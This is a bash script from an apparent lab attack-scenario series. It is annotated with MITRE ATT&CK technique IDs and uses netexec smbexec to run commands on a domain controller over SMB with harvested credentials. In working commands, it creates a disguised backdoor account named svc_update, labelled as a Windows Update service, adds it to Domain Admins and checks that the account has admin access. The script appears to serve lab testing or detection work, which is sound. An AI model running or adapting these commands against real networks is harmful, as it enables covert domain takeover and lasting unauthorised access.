#!/bin/bash
# Phase 4 step 8 — remote execution on DC01 + backdoor Domain Admin
#   T1021.002 SMB/Windows Admin Shares + T1569.002 Service Execution (netexec smbexec: creates a
#   temporary service over SMB 445, like PsExec but without uploading a binary)
#   T1136.002 Create Account: Domain Account, T1098 Account Manipulation (add to Domain Admins)
# First try was impacket-wmiexec (T1047): it hung, DC01's Windows Firewall does not open the WMI
# dynamic RPC ports to the ATTACK zone. SMB 445 has to be open on a DC, so the attacker switched.
# The account is named like a service account to blend in.
# CLEANUP afterwards: scripts/attack-scenarios/99-cleanup.sh (deletes svc_update).
# Run: python scripts/labssh.py kali01 -f scripts/attack-scenarios/08-persistence.sh
set -u
cd /home/kali
P=$(cat .da-assumed)
BP="Upd@te-$(tr -dc 'a-z0-9' </dev/urandom | head -c 8)"
X() { timeout 90 netexec smb 10.10.10.10 -u it.helpdesk -p "$P" --exec-method smbexec -x "$1" </dev/null 2>/dev/null         | grep -vE "\[\*\]|\[\+\]" | sed -E 's/^SMB +[0-9.]+ +445 +DC01 +//' | grep -v '^\s*$'; }
echo "== start $(date -u +%FT%TZ)"
echo "== who am I on DC01 (smbexec)"
X 'whoami & hostname'
echo "== create backdoor account and make it Domain Admin"
X "net user svc_update $BP /add /domain /comment:\"Windows Update service\""
X 'net group "Domain Admins" svc_update /add /domain'
echo "== verify: backdoor account works on DC01 (Pwn3d! = admin)"
timeout 60 netexec smb 10.10.10.10 -u svc_update -p "$BP" </dev/null 2>/dev/null | grep -F '[+]' | sed -E 's/:[^ ]+/:******/'
echo "== end $(date -u +%FT%TZ)"
